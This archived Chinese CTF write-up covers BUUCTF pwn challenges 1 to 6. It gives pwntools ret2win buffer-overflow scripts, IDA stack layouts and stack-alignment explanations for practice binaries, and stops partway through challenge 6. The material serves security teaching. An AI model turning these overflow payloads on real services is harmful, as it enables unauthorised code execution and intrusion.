---
title: BUUCTF-Pwn-wp(1-12) – Snk0xHeart
author: snk0xheart
blog_name: Snk0xHeart
blog_url: https://snk0xheart.top/
source_url: https://snk0xheart.top/buuctf-pwn-wp
published_at: '2026-04-02'
archived_at: '2026-12-29'
category: 10-ctf-writeups
tags:
- BUUCTF
- CTF
- Pwn
- 网络安全
summary: PS：以下题目均在BUUCTF 1、test_your_nc（含Pwn环境搭建）（nc 连接） 前提简要： 虚…
license: 版权归原作者所有
content_hash: sha256:ad472dfebfb7efdd9414bc46f2810e4828378e694c7f4bc3708c95d178ce5244
---

> **原文标题**：BUUCTF-Pwn-wp(1-12) – Snk0xHeart
> **作者 / 博客**：snk0xheart（[Snk0xHeart](https://snk0xheart.top/)）
> **原文链接**：<https://snk0xheart.top/buuctf-pwn-wp>
> **发布日期**：2026-04-02 ｜ **归档日期**：2026-12-29
> **版权声明**：本文归档仅用于网络安全技术学习与防原链接失效备份，版权归原作者所有。如原作者不希望被收录，请提交 Issue，我们将第一时间移除。

---

本文最后更新于 228 天前，其中的信息可能已经有所发展或是发生改变。

PS：以下题目均在[BUUCTF](https://buuoj.cn/challenges)

# 1、test_your_nc（含Pwn环境搭建）（nc 连接）

## 前提简要：

虚拟机版本：Ubuntu24.04
pwn环境搭配如下（后面若有其他这个链接没有配置上的工具，都会在相应题目部分给出更新/分享/提示）
链接: [Pwn环境搭建](https://blog.csdn.net/j284886202/article/details/139352067?spm=1001.2014.3001.5502)
都是基于个人理解，不一定完全正确!!!

## 题目

![](./images/01.webp)

先启动靶机

![](./images/02.webp)

## 方法一：

常规测试

直接在虚拟机nc与靶机进行连接

![](./images/03.webp)

这道题连接后可能会没有显示东西出来，输入ls查看里面有啥文件（ls：列出当前地址/当前目录下的文件与子目录）

这里我们看到有flag文件

![](./images/04.webp)

输入cat flag即可找到flag，返回题目输入答案并提交即可（cat：查看文件内容）

![](./images/05.webp)

## 方法二：

脚本（exp）——题目常规做法

先把文件拖入虚拟机，用checksec命令查看该文件信息

![](./images/06.webp)

我们用AI进行分析

- **Arch: amd64 – 64 – little**：表示该文件的架构是 64 位小端序的 AMD64 架构 。
- **RELRO: Partial RELRO**：RELRO（Relocation Read – Only）是一种针对共享库重定位表的保护机制。Partial RELRO 意味着部分重定位表在程序加载后变为只读，能防范一些通过修改全局偏移表（GOT）进行的攻击，但防护程度不如 Full RELRO 。
- **Stack: No canary found**：Stack Canary 是一种栈保护机制，向栈中插入随机值（canary 值），函数返回时检查其是否被修改来判断栈是否遭受缓冲区溢出攻击。这里表示该文件未启用 Stack Canary 保护 。
- **NX: NX enabled**：NX（No – eXecute）即不可执行，使栈、堆等内存区域不可执行，阻止攻击者在这些区域植入并执行恶意代码，这里已启用 。
- **PIE: PIE enabled**：PIE（Position – Independent Executable）即地址无关可执行文件，让程序每次加载地址随机化，增加攻击者利用固定地址进行攻击的难度，这里已启用 。
- **Stripped: No** ：表示该文件没有被 strip（去除符号表等调试信息），保留了符号表等信息，便于调试和分析。

后我们把文件拖入IDA（64位）进行查看（IDA自行网上搜索下载安装）

拖入后，弹出来的提示一直按确定即可（其他也基本一致，后不赘述）

![](./images/07.webp)

然后我们就来到这样的位置

先找到左边的main函数，双击进入

![](./images/08.webp)

先显示出的是汇编代码，我们按F5转换为伪代码C语言，便于我们查看（转换成C语言后，可以按Tab键回到汇编代码）

![](./images/09.webp)

直接给出system(“/bin/sh”);

权限就直接给你了，因此我们啥也不用操作，直接与其进行连接即可

![](./images/10.webp)

先用vim命令创建一个新文件夹（vim后面的文件名自己喜欢起啥就起啥，这里用题目名字来起）

（vim：打开文件，若没有该文件就创建一个新文件并用输入名字作为文件名）

![](./images/11.webp)

进入文件后，按i/a进入编辑模式，然后输入以下代码

这里每行开头的”r”可用其他字母代替，比如第二和第三行代码的第一个r，但其后面的代码则不能改

需要注意的是，这个最前面的“r”改成的字母得前后保持一致,就比如我现在是p=remote()，那么后面的一些代码开头都要用p，比如下面脚本中的p.interactive()，否则会出错

一句话：`r` 是你给连接对象起的变量名，可以换，但前后必须一致；点后面的 `sendline()`、`recv()`、`interactive()` 是库规定的方法名，不能乱改。

原理：**`remote()` 创建了一个连接对象，`r` / `p` 只是保存这个对象的变量名；后面调用方法时，Python 必须通过同一个变量名找到这个对象。**

![](./images/12.webp)

完毕，按左上角的Esc退出编辑模式，后按:wq，保存并退出文件

（:wq，保存并退出，:q，不保存并退出，若有无法退出的情况，在后面加个!即可。eg:”:wq!”）

（注：若有错误，可直接:q退出再进入一次即可，不用自己慢慢删）

代码如下

```
#导入pwntools模块：
from pwn import *

#和靶机进行连接：
r = remote("ip",端口)

#获取靶机交互式终端：
r.interactive()
```

IP和端口按实际输入

![](./images/13.webp)

给权限

![](./images/14.webp)

运行该脚本

然后ls（后面步骤与方法一，一致，不再赘述）

# 2、rip（gets栈溢出，64位栈对齐）

## 题目

![](./images/15.webp)

## 方法一

常规，启动靶机，扔进虚拟机checksec

![](./images/16.webp)

64位，没有栈保护

扔进IDA（64位），找到main，F5反编译

如下

![](./images/17.webp)

其他没啥用，我们看到有gets函数（gets函数不会检查输入字符串的长度，若用户输入的字符串长度超过了 `str` 所指向数组的大小，就会发生缓冲区溢出。）

gets 会一直读取到换行符 \n 或 EOF 为止，并且不会检查目标缓冲区大小；如果输入超过缓冲区容量，就会继续向后写，造成栈溢出。

`gets(&s)` 会把我们在 `please input` 后输入的内容，从标准输入读取进来，并写入到 `&s` 指向的栈内存中。因为 `gets` 不检查输入长度，所以如果输入内容超过 `s` 原本的空间，就会继续覆盖后面的栈数据，造成栈溢出。

我们双击s

![](./images/18.webp)

自上往下看，从第一个 `s` 到最后一个 `s`，这段标蓝的区域就是以 `&s` 为起始地址的栈空间，也就是 `s` 对应的缓冲区。我们需要先发送数据把这段缓冲区填满。

填满 `s` 后，还没有到返回地址 `r`，中间还隔着 8 字节的 saved rbp。于是我们在前面填充的基础上，再发送 8 字节数据覆盖 saved rbp。这样后面再写入的数据就会到达返回地址 `r` 的位置。

然后我们把**后门函数的地址**写到返回地址 `r` 的位置。`r` 表示函数返回时要跳转到的地址，正常情况下函数执行完后会回到**调用这个函数之后的下一条指令**；但现在我们把返回地址覆盖成了后门函数的地址，所以程序返回时就会跳转到后门函数，从而拿到 shell。

计算要塞进去的数据大小：
用自上往下的第一个`s`左边的F（即0xF，十六进制中的F=十进制中的15）减去自上往下的第二个`s`左边的0（即0x0，十六进制中的0=十进制中的0），即得大小为15，然后再加上第二个`s`和`r`之间的距离8字节（可以看r左边的8,因为上面s左边是0嘛，相差8；或者是看s右边的8也行，都是一个意思，但是不要重复加就行），最终我们算出是15+8=23

深入理解一下栈布局：（上面计算只是为了方便看懂，具体主要是这样的）

```
rbp-0xF  ← s 开始
...
rbp-0x1  ← s 最后一个字节
rbp+0x0  ← saved rbp 开始
...
rbp+0x7  ← saved rbp 最后一个字节
rbp+0x8  ← 返回地址 r 开始
```

在计算大小时，很多时候是用这种“左闭右开”的方式理解：
e.g.在计算 `s` 的大小时，可以用“左闭右开”的方式理解：

```
[rbp-0xF, rbp+0x0)
```

也就是从 `rbp-0xF` 开始，到 `rbp+0x0` 前面结束，因此大小为 `0xF = 15` 字节。

然后我们按Shift+F12打开string窗口，一键找出所有的字符串，去寻找它的后门函数

![](./images/19.webp)

我们看到system和/bin/sh

system点进去没啥东西，我们双击点进/bin/sh

![](./images/20.webp)

然后直接按Ctrl+x查看是哪里调用了它

![](./images/21.webp)

确定

![](./images/22.webp)

发现是fun函数，直接把401186（fun函数地址）复制下来

然后返回虚拟机编写exp

![](./images/23.webp)

代码如下

```
#导入pwntools模块：
from pwn import *

#和靶机进行连接：
r = remote("node5.buuoj.cn",29132)

#定义 payload
payload = b'a' * 23 +p64(0x40118A)+ p64(0x401186)

#发送payload
r.sendline(payload)

#获取靶机交互式终端：
r.interactive()
```

注：这里直接塞字节数据和填后门函数地址是不行的

觉得自己脚本没写错就要考虑栈对齐（64位程序，32位的很少有这个问题）：

需要找lea的地址或者该函数结束即retn的地址,写在(空括号内)

payload = b’a’ * 23 + ()+ p64(0x401198) ——这是没有考虑栈对齐时的payload（减去+（））

即：
如果确认 payload 的偏移和后门函数地址都没有问题，但程序仍然崩溃，就要考虑 64 位程序的栈对齐问题（32位的很少有这个问题）

在 64 位 Linux 程序中，函数在调用其他函数前通常要求 `rsp` 按 16 字节对齐。而 ret2win 是通过覆盖返回地址，让程序执行 `ret` 后直接跳转到后门函数，并不是通过正常的 `call` 指令调用后门函数，所以进入后门函数时的栈状态可能和正常调用时差 8 字节

如果后门函数内部又调用了 `system("/bin/sh")`，而此时 `rsp` 没有 16 字节对齐，就可能导致程序在 `system` 内部崩溃

解决方法一般有两种。第一种是在后门函数地址前面加一个单独的 `ret` 指令地址。因为 `ret` 会弹出 8 字节，使 `rsp` 增加 8，从而调整栈对齐。payload 可以写成：

```
payload = padding + p64(ret_addr) + p64(backdoor_addr)
```

第二种是直接跳到后门函数中 `lea rdi, "/bin/sh"` 这类准备参数的位置，跳过函数开头的 `push rbp;`。这样可以避免 `push rbp` 再次改变 `rsp`，从而绕过栈不对齐导致的崩溃

简单来说，找 `ret/retn` 是为了多弹出 8 字节调整 `rsp`；找 `lea` 是为了跳过函数开头影响栈的指令，直接执行调用 `system` 前的关键代码

这里我们找到的后门函数地址是fun的

我们拖动IDA上方蓝条

![](./images/24.webp)

找到fun函数所在地址

![](./images/25.webp)

注：
（1）直接拖动找（在蓝色区域范围内）
（2）在上面找到后门函数的时候（此页面）点击这个白色小箭头，即可来到fun函数附近（注:在汇编页面的时候拖，而不是c语言）

![](./images/26.webp)

我上面填的地址是lea的，你们可自行尝试retn的地址（fun函数内的）

![](./images/27.webp)

## 方法二

其他步骤基本同上

（对比一下不同方法的exp就知道区别了，方法三同理）

方法二 `b'a' * 15 + p64(0x401186)` 按栈布局来看，`15` 字节只填满了 `s`，后面的 `p64(0x401186)` 实际覆盖的是 saved rbp，而不是返回地址 `r`。因此它不是标准的覆盖 RIP 写法。它如果能运行成功，更多是依赖具体程序返回流程、saved rbp 被污染后的影响，或者 `gets` 自动补 `\0` 造成的低字节覆盖，不能作为稳定通用的 ret2win 原理来讲（具体的可以自己动态调试一下，这里不加展示）

![](./images/28.webp)

代码如下

```
#导入pwntools模块：
from pwn import *

#和靶机进行连接：
r = remote("node5.buuoj.cn",29034)

#定义 payload
payload = b'a' * 15+ p64(0x401186)
#注：b前缀表示这是一个字节串
#b'a' 代表一个包含单个字节 a 的字节串
#''里的字母可替换成任意其他字符
#其实b'a' * 15就是我们塞进去的字节数据
#然后因为这个程序是64位的，所以我们写成p64（32位的即写成p32）
#p64 函数的作用是把一个64位的整数（以十六进制表示）转换为对应的 8 字节小端序字节串
#p64（）内的即上面找到的后门函数地址，我们通常用Python编写脚本
#因此有以下规定
#二进制：加 0b 或者 0B，例如 0b1010。
#八进制：加 0o 或者 0O，例如 0o12。
#十进制：无需加前缀，直接写数字，例如 10。
#十六进制：加 0x 或者 0X，例如 0xA。

#发送payload
r.sendline(payload)

#获取靶机交互式终端：
r.interactive()
```

![](./images/29.webp)

然后常规，得出flag

## 方法三

```
#导入pwntools模块：
from pwn import *

#和靶机进行连接：
r = remote("node5.buuoj.cn",29034)

#定义 payload
payload = b'a' * 23 + p64(0x401186+1)

#发送payload
r.sendline(payload)

#获取靶机交互式终端：
r.interactive()
```

![332](./images/30.webp)

方法三的 `0x401186 + 1`，意思就是：

> 不从 `push rbp` 开始执行，而是跳过 `push rbp`，从下一条指令开始执行。

`push rbp` 会让：

```
rsp -= 8
```

它会改变栈顶位置，可能破坏 64 位程序需要的 16 字节栈对齐。

```
push rbp
```

这条指令长度通常是 1 字节，具体上图我们可以看出

方法三本质是：

> 用 `23` 字节填充到返回地址，然后把返回地址改成 `fun+1`，跳过 `push rbp`，避免它影响 `rsp`，从而让后面的 `system("/bin/sh")` 能正常执行

# 3、warmup_csaw_2016（gets栈溢出）

## 题目

![](./images/31.webp)

## 做法

扔进虚拟机checksec

![](./images/32.webp)

64位，没开栈保护

扔进IDA（64位），找到main，F5反编译

![](./images/33.webp)

跟上一题差不多，其他没啥作用

然后我们看到`sprintf` 函数，它和gets函数差不多，都可以导致栈溢出

这题里 sprintf 会把 sub_4006D0 的地址按 “%p\n” 的格式写入 s，所以结果里会包含一个换行符 \n，无法造成栈溢出，也就是我们无法利用`sprintf` 函数进行栈溢出，只能利用gets函数

`(sprintf` 函数不会检查目标缓冲区 `str` 的大小，如果格式化后的字符串长度超过了缓冲区的大小，就会导致缓冲区溢出）

（gets函数不会检查输入字符串的长度，若用户输入的字符串长度超过了 `str` 所指向数组的大小，就会发生缓冲区溢出。）

我们点进v5

完整代码，v5对应的是var_40

```
-0000000000000080 ; D/A/*   : change type (data/ascii/array)
-0000000000000080 ; N       : rename
-0000000000000080 ; U       : undefine
-0000000000000080 ; Use data definition commands to create local variables and function arguments.
-0000000000000080 ; Two special fields " r" and " s" represent return address and saved registers.
-0000000000000080 ; Frame size: 80; Saved regs: 8; Purge: 0
-0000000000000080 ;
-0000000000000080
-0000000000000080 s               db ?
-000000000000007F                 db ? ; undefined
-000000000000007E                 db ? ; undefined
-000000000000007D                 db ? ; undefined
-000000000000007C                 db ? ; undefined
-000000000000007B                 db ? ; undefined
-000000000000007A                 db ? ; undefined
-0000000000000079                 db ? ; undefined
-0000000000000078                 db ? ; undefined
-0000000000000077                 db ? ; undefined
-0000000000000076                 db ? ; undefined
-0000000000000075                 db ? ; undefined
-0000000000000074                 db ? ; undefined
-0000000000000073                 db ? ; undefined
-0000000000000072                 db ? ; undefined
-0000000000000071                 db ? ; undefined
-0000000000000070                 db ? ; undefined
-000000000000006F                 db ? ; undefined
-000000000000006E                 db ? ; undefined
-000000000000006D                 db ? ; undefined
-000000000000006C                 db ? ; undefined
-000000000000006B                 db ? ; undefined
-000000000000006A                 db ? ; undefined
-0000000000000069                 db ? ; undefined
-0000000000000068                 db ? ; undefined
-0000000000000067                 db ? ; undefined
-0000000000000066                 db ? ; undefined
-0000000000000065                 db ? ; undefined
-0000000000000064                 db ? ; undefined
-0000000000000063                 db ? ; undefined
-0000000000000062                 db ? ; undefined
-0000000000000061                 db ? ; undefined
-0000000000000060                 db ? ; undefined
-000000000000005F                 db ? ; undefined
-000000000000005E                 db ? ; undefined
-000000000000005D                 db ? ; undefined
-000000000000005C                 db ? ; undefined
-000000000000005B                 db ? ; undefined
-000000000000005A                 db ? ; undefined
-0000000000000059                 db ? ; undefined
-0000000000000058                 db ? ; undefined
-0000000000000057                 db ? ; undefined
-0000000000000056                 db ? ; undefined
-0000000000000055                 db ? ; undefined
-0000000000000054                 db ? ; undefined
-0000000000000053                 db ? ; undefined
-0000000000000052                 db ? ; undefined
-0000000000000051                 db ? ; undefined
-0000000000000050                 db ? ; undefined
-000000000000004F                 db ? ; undefined
-000000000000004E                 db ? ; undefined
-000000000000004D                 db ? ; undefined
-000000000000004C                 db ? ; undefined
-000000000000004B                 db ? ; undefined
-000000000000004A                 db ? ; undefined
-0000000000000049                 db ? ; undefined
-0000000000000048                 db ? ; undefined
-0000000000000047                 db ? ; undefined
-0000000000000046                 db ? ; undefined
-0000000000000045                 db ? ; undefined
-0000000000000044                 db ? ; undefined
-0000000000000043                 db ? ; undefined
-0000000000000042                 db ? ; undefined
-0000000000000041                 db ? ; undefined
-0000000000000040 var_40          db ?
-000000000000003F                 db ? ; undefined
-000000000000003E                 db ? ; undefined
-000000000000003D                 db ? ; undefined
-000000000000003C                 db ? ; undefined
-000000000000003B                 db ? ; undefined
-000000000000003A                 db ? ; undefined
-0000000000000039                 db ? ; undefined
-0000000000000038                 db ? ; undefined
-0000000000000037                 db ? ; undefined
-0000000000000036                 db ? ; undefined
-0000000000000035                 db ? ; undefined
-0000000000000034                 db ? ; undefined
-0000000000000033                 db ? ; undefined
-0000000000000032                 db ? ; undefined
-0000000000000031                 db ? ; undefined
-0000000000000030                 db ? ; undefined
-000000000000002F                 db ? ; undefined
-000000000000002E                 db ? ; undefined
-000000000000002D                 db ? ; undefined
-000000000000002C                 db ? ; undefined
-000000000000002B                 db ? ; undefined
-000000000000002A                 db ? ; undefined
-0000000000000029                 db ? ; undefined
-0000000000000028                 db ? ; undefined
-0000000000000027                 db ? ; undefined
-0000000000000026                 db ? ; undefined
-0000000000000025                 db ? ; undefined
-0000000000000024                 db ? ; undefined
-0000000000000023                 db ? ; undefined
-0000000000000022                 db ? ; undefined
-0000000000000021                 db ? ; undefined
-0000000000000020                 db ? ; undefined
-000000000000001F                 db ? ; undefined
-000000000000001E                 db ? ; undefined
-000000000000001D                 db ? ; undefined
-000000000000001C                 db ? ; undefined
-000000000000001B                 db ? ; undefined
-000000000000001A                 db ? ; undefined
-0000000000000019                 db ? ; undefined
-0000000000000018                 db ? ; undefined
-0000000000000017                 db ? ; undefined
-0000000000000016                 db ? ; undefined
-0000000000000015                 db ? ; undefined
-0000000000000014                 db ? ; undefined
-0000000000000013                 db ? ; undefined
-0000000000000012                 db ? ; undefined
-0000000000000011                 db ? ; undefined
-0000000000000010                 db ? ; undefined
-000000000000000F                 db ? ; undefined
-000000000000000E                 db ? ; undefined
-000000000000000D                 db ? ; undefined
-000000000000000C                 db ? ; undefined
-000000000000000B                 db ? ; undefined
-000000000000000A                 db ? ; undefined
-0000000000000009                 db ? ; undefined
-0000000000000008                 db ? ; undefined
-0000000000000007                 db ? ; undefined
-0000000000000006                 db ? ; undefined
-0000000000000005                 db ? ; undefined
-0000000000000004                 db ? ; undefined
-0000000000000003                 db ? ; undefined
-0000000000000002                 db ? ; undefined
-0000000000000001                 db ? ; undefined
+0000000000000000  s              db 8 dup(?)
+0000000000000008  r              db 8 dup(?)
+0000000000000010
+0000000000000010 ; end of stack variables
```

经典栈溢出问题，跟上一道题一样

算一下，从var_40到最后一个s是64（4*16=64，即v5的大小为64）然后再加上中间隔着的saved rbp的8个字节，共是72，下面那个r代表的是返回地址，我们在这里写入后门函数地址

Shift+F12打开string窗口，一键找出所有的字符串，去寻找它的后门函数

![](./images/34.webp)

我们看到system函数

点进去

![](./images/35.webp)

Ctrl+x看看是哪个函数调用了

![](./images/36.webp)

发现没有啥，然后我们回去，发现了cat flag.txt

![](./images/37.webp)

操作同上

![](./images/38.webp)

找到后门函数地址40060D

编写exp

![](./images/39.webp)

代码如下

```
#导入pwntools模块：
from pwn import *

#和靶机进行连接：
r = remote("node5.buuoj.cn",29343)

#定义 payload
payload = b'a' * 72+ p64(0x40060D)

#发送payload
r.sendline(payload)

#获取靶机交互式终端：
r.interactive()
```

payload不懂的请移步至本系列上篇代码注释（rip 的方法二)

![](./images/40.webp)

最后，得出flag

# 4、ciscn_2019_n_1（gets栈溢出覆盖浮点变量）

## 题目

![](./images/41.webp)

## 做法

开虚拟机，扔进去checksec

![](./images/42.webp)

64位，还是没有开栈保护

扔进IDA（64位），找到main，F5反编译

![](./images/43.webp)

都点一下，感觉没啥东西

然后我们点到func的时候

![](./images/44.webp)

我们看到了熟悉的gets函数还有system(“cat /flag”)

这里，我们对这个程序进行栈溢出，在v1到v2间塞入字节数据，然后让v2=11.28125，我们就可以得到flag

我们点进gets函数括号中的v1，v1对应的是var_30，v2对应var_4

完整代码如下

```
-0000000000000030 ; D/A/*   : change type (data/ascii/array)
-0000000000000030 ; N       : rename
-0000000000000030 ; U       : undefine
-0000000000000030 ; Use data definition commands to create local variables and function arguments.
-0000000000000030 ; Two special fields " r" and " s" represent return address and saved registers.
-0000000000000030 ; Frame size: 30; Saved regs: 8; Purge: 0
-0000000000000030 ;
-0000000000000030
-0000000000000030 var_30          db ?
-000000000000002F                 db ? ; undefined
-000000000000002E                 db ? ; undefined
-000000000000002D                 db ? ; undefined
-000000000000002C                 db ? ; undefined
-000000000000002B                 db ? ; undefined
-000000000000002A                 db ? ; undefined
-0000000000000029                 db ? ; undefined
-0000000000000028                 db ? ; undefined
-0000000000000027                 db ? ; undefined
-0000000000000026                 db ? ; undefined
-0000000000000025                 db ? ; undefined
-0000000000000024                 db ? ; undefined
-0000000000000023                 db ? ; undefined
-0000000000000022                 db ? ; undefined
-0000000000000021                 db ? ; undefined
-0000000000000020                 db ? ; undefined
-000000000000001F                 db ? ; undefined
-000000000000001E                 db ? ; undefined
-000000000000001D                 db ? ; undefined
-000000000000001C                 db ? ; undefined
-000000000000001B                 db ? ; undefined
-000000000000001A                 db ? ; undefined
-0000000000000019                 db ? ; undefined
-0000000000000018                 db ? ; undefined
-0000000000000017                 db ? ; undefined
-0000000000000016                 db ? ; undefined
-0000000000000015                 db ? ; undefined
-0000000000000014                 db ? ; undefined
-0000000000000013                 db ? ; undefined
-0000000000000012                 db ? ; undefined
-0000000000000011                 db ? ; undefined
-0000000000000010                 db ? ; undefined
-000000000000000F                 db ? ; undefined
-000000000000000E                 db ? ; undefined
-000000000000000D                 db ? ; undefined
-000000000000000C                 db ? ; undefined
-000000000000000B                 db ? ; undefined
-000000000000000A                 db ? ; undefined
-0000000000000009                 db ? ; undefined
-0000000000000008                 db ? ; undefined
-0000000000000007                 db ? ; undefined
-0000000000000006                 db ? ; undefined
-0000000000000005                 db ? ; undefined
-0000000000000004 var_4           dd ?
+0000000000000000  s              db 8 dup(?)
+0000000000000008  r              db 8 dup(?)
+0000000000000010
+0000000000000010 ; end of stack variables
```

v1到v2的大小为3*16-4=44，这就是我们要输入的数据大小

（补充：db是1个字节，dd是4个字节，dq是8个字节）

然后我们找一个可以把浮点数换成16进制数的网址（要统一进制）

这里给出一个网址（是否有病毒等风险自辨，资源来自互联网）

<http://www.speedfly.cn/tools/hexconvert/>

我们把11.28125换成16进制数，即是41348000（注意去掉数字间的空格）

![](./images/45.webp)

我们编写exp

![](./images/46.webp)

代码如下

```
#导入pwntools模块：
from pwn import *

#和靶机进行连接：
r = remote("node5.buuoj.cn",26405)

#定义 payload
payload = b'a' * 44+ p64(0x41348000)

#发送payload
r.sendline(payload)

#获取靶机交互式终端：
r.interactive()
```

然后常规，得出flag

![](./images/47.webp)

# 5、pwn1_sctf_2016（fgets栈溢出、字符串替换绕过长度限制）

## 题目

![](./images/48.webp)

## 做法

开虚拟机，checksec

![](./images/49.webp)

32位，还是没开栈保护

扔进IDA（32位），找到main，F5反编译

![](./images/50.webp)

没有啥，点进去vuln看看

![](./images/51.webp)

眼花缭乱，先按Shift+F12打开string窗口，一键找出所有的字符串，看看有啥

![](./images/52.webp)

诶，有个cat flag，点进去，然后Ctrl+x，确定

![](./images/53.webp)

按Tab转成c语言看下

![](./images/54.webp)

喔，后门函数这不找到了嘛，然后回去看看vuln函数

![](./images/51.webp)

我们看到第12行的fgets函数，这是我们的输入点，限制在32个字符

不熟悉这个函数，求助一下AI：

1、可导致栈溢出

2、在正常使用时，`n` 代表要读取的最大字符数（包含字符串结束符 `'\0'`），`fgets` 会保证最多读取 `n - 1` 个字符到 `str` 所指向的缓冲区中，并在末尾添加 `'\0'`

（即这题的fgets函数限制是在31个字符）

点进fgets函数括号里的s看下，完整代码如下

s对应第37行的s

```
-00000058 ; D/A/*   : change type (data/ascii/array)
-00000058 ; N       : rename
-00000058 ; U       : undefine
-00000058 ; Use data definition commands to create local variables and function arguments.
-00000058 ; Two special fields " r" and " s" represent return address and saved registers.
-00000058 ; Frame size: 58; Saved regs: 4; Purge: 0
-00000058 ;
-00000058
-00000058                 db ? ; undefined
-00000057                 db ? ; undefined
-00000056                 db ? ; undefined
-00000055                 db ? ; undefined
-00000054                 db ? ; undefined
-00000053                 db ? ; undefined
-00000052                 db ? ; undefined
-00000051                 db ? ; undefined
-00000050                 db ? ; undefined
-0000004F                 db ? ; undefined
-0000004E                 db ? ; undefined
-0000004D                 db ? ; undefined
-0000004C                 db ? ; undefined
-0000004B                 db ? ; undefined
-0000004A                 db ? ; undefined
-00000049                 db ? ; undefined
-00000048                 db ? ; undefined
-00000047                 db ? ; undefined
-00000046                 db ? ; undefined
-00000045                 db ? ; undefined
-00000044                 db ? ; undefined
-00000043                 db ? ; undefined
-00000042                 db ? ; undefined
-00000041                 db ? ; undefined
-00000040                 db ? ; undefined
-0000003F                 db ? ; undefined
-0000003E                 db ? ; undefined
-0000003D                 db ? ; undefined
-0000003C s               db ?
-0000003B                 db ? ; undefined
-0000003A                 db ? ; undefined
-00000039                 db ? ; undefined
-00000038                 db ? ; undefined
-00000037                 db ? ; undefined
-00000036                 db ? ; undefined
-00000035                 db ? ; undefined
-00000034                 db ? ; undefined
-00000033                 db ? ; undefined
-00000032                 db ? ; undefined
-00000031                 db ? ; undefined
-00000030                 db ? ; undefined
-0000002F                 db ? ; undefined
-0000002E                 db ? ; undefined
-0000002D                 db ? ; undefined
-0000002C                 db ? ; undefined
-0000002B                 db ? ; undefined
-0000002A                 db ? ; undefined
-00000029                 db ? ; undefined
-00000028                 db ? ; undefined
-00000027                 db ? ; undefined
-00000026                 db ? ; undefined
-00000025                 db ? ; undefined
-00000024                 db ? ; undefined
-00000023                 db ? ; undefined
-00000022                 db ? ; undefined
-00000021                 db ? ; undefined
-00000020                 db ? ; undefined
-0000001F                 db ? ; undefined
-0000001E                 db ? ; undefined
-0000001D                 db ? ; undefined
-0000001C var_1C          db ?
-0000001B                 db ? ; undefined
-0000001A                 db ? ; undefined
-00000019                 db ? ; undefined
-00000018 var_18          db ?
-00000017                 db ? ; undefined
-00000016                 db ? ; undefined
-00000015                 db ? ; undefined
-00000014                 db ? ; undefined
-00000013                 db ? ; undefined
-00000012                 db ? ; undefined
-00000011 var_11          db ?
-00000010 var_10          db ?
-0000000F                 db ? ; undefined
-0000000E                 db ? ; undefined
-0000000D                 db ? ; undefined
-0000000C                 db ? ; undefined
-0000000B                 db ? ; undefined
-0000000A                 db ? ; undefined
-00000009 var_9           db ?
-00000008                 db ? ; undefined
-00000007                 db ? ; undefined
-00000006                 db ? ; undefined
-00000005                 db ? ; undefined
-00000004 var_4           dd ?
+00000000  s              db 4 dup(?)
+00000004  r              db 4 dup(?)
+00000008
+00000008 ; end of stack variables
```

得知，s到r的大小为0x3C+4=64，后门函数也有了

因此，这里我们考虑构造栈溢出，但是因为fgets函数限制了输入字符

64>31，因此我们不能直接塞字节数据进去，

我们回到vuln函数，继续往下看，看到you，I 还有replace（替换）

![](./images/51.webp)

于是我们想到——在限制输入字符的情况下填满它，就得把 I 换成you

算一下要换多少个——64/3=21余1（换21个，然后塞一个字节数据进去就可以了）

（注：换20个，然后塞4个字节数据等等也是可以的，自己换下试试，我这里试到换18个，塞10个字节数据进去就得不出flag了，正常来说输入字符范围在31个以内都可以的，也许fgets函数里本来就有些东西吧，就像你分一个200G的盘，它的可用内存总没有200G一般）

【遇到这种换字符的不知道要用总数除以多少的，除数的算法具体是用一个要换成的字符的字节大小除以一个原始没换的字符的字节大小。用这道题举例，就是：被除数 you（1个you要换成的字节大小）除以 除数 I （1个I要换成的字节大小）得出（即3/1也就是3）】

至此，我们构造exp

![](./images/55.webp)

代码如下

```
#导入pwntools模块：
from pwn import *

#和靶机进行连接：
r = remote("node5.buuoj.cn",29891)

#定义 payload
payload = b'I' * 21 + b'a' * 1 + p32(0x8048F0D)

#发送payload
r.sendline(payload)

#获取靶机交互式终端：
r.interactive()
```

得出flag

![](./images/56.webp)

# 6、jarvisoj_level0（read栈溢出）

## 题目

![](./images/57.webp)

## 做法

开虚拟机，checksec

![](./images/58.webp)

64位，没开栈保护

扔进IDA（64位），找到main，F5反编译

![](./images/59.webp)

没啥，点进vulnerable_function

![](./images/60.webp)

还是没啥，我们点进缓冲区（buf）看下

完整代码如下

```
-0000000000000080 ; D/A/*   : change type (data/ascii/array)
-0000000000000080 ; N       : rename
-0000000000000080 ; U       : undefine
-0000000000000080 ; Use data definition commands to create local variables and function arguments.
-0000000000000080 ; Two special fields " r" and " s" represent return address and saved registers.
-0000000000000080 ; Frame size: 80; Saved regs: 8; Purge: 0
-0000000000000080 ;
-0000000000000080
-0000000000000080 buf             db ?
-000000000000007F                 db ? ; undefined
-000000000000007E                 db ? ; undefined
-000000000000007D                 db ? ; undefined
-000000000000007C                 db ? ; undefined
-000000000000007B                 db ? ; undefined
-000000000000007A                 db ? ; undefined
-0000000000000079                 db ? ; undefined
-0000000000000078                 db ? ; undefined
-0000000000000077                 db ? ; undefined
-0000000000000076                 db ? ; undefined
-0000000000000075                 db ? ; undefined
-0000000000000074                 db ? ; undefined
-0000000000000073                 db ? ; undefined
-0000000000000072                 db ? ; undefined
-0000000000000071                 db ? ; undefined
-0000000000000070                 db ? ; undefined
-000000000000006F                 db ? ; undefined
-000000000000006E                 db ? ; undefined
-000000000000006D                 db ? ; undefined
-000000000000006C                 db ? ; undefined
-000000000000006B                 db ? ; undefined
-000000000000006A                 db ? ; undefined
-0000000000000069                 db ? ; undefined
-0000000000000068                 db ? ; undefined
-0000000000000067                 db ? ; undefined
-0000000000000066                 db ? ; undefined
-0000000000000065                 db ? ; undefined
-0000000000000064                 db ? ; undefined
-0000000000000063                 db ? ; undefined
-0000000000000062                 db ? ; undefined
-0000000000000061                 db ? ; undefined
-0000000000000060                 db ? ; undefined
-000000000000005F                 db ? ; undefined
-000000000000005E                 db ? ; undefined
-000000000000005D                 db ? ; undefined
-000000000000005C                 db ? ; undefined
-000000000000005B                 db ? ; undefined
-000000000000005A                 db ? ; undefined
-0000000000000059                 db ? ; undefined
-0000000000000058                 db ? ; undefined
-0000000000000057                 db ? ; undefined
-0000000000000056                 db ? ; undefined
-0000000000000055                 db ? ; undefined
-0000000000000054                 db ? ; undefined
-0000000000000053                 db ? ; undefined
-0000000000000052                 db ? ; undefined
-0000000000000051                 db ? ; undefined
-0000000000000050                 db ? ; undefined
-000000000000004F                 db ? ; undefined
-000000000000004E                 db ? ; undefined
-000000000000004D                 db ? ; undefined
